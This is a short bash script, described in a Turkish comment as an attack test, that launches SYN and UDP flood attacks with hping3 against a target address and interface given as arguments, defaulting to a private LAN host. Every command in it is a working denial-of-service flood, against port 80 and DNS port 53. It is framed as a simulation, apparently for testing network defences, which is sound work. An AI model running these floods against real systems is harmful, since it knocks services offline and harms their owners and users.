#!/bin/bash
# scripts/attack_simulator.sh
# Saldırı testi: SYN ve UDP flood simülasyonu yapar

set -e

IFACE=${1:-eth0}
TARGET=${2:-192.168.1.100}

echo "[*] Starting attack simulation on $TARGET via $IFACE..."

echo "[*] SYN Flood (hping3)..."
sudo hping3 -c 10000 -d 120 -S -w 64 -p 80 --flood --interface $IFACE $TARGET

echo "[*] UDP Flood (hping3)..."
sudo hping3 --udp -c 5000 -d 120 -p 53 --flood --interface $IFACE $TARGET

echo "[+] Attack simulation completed."
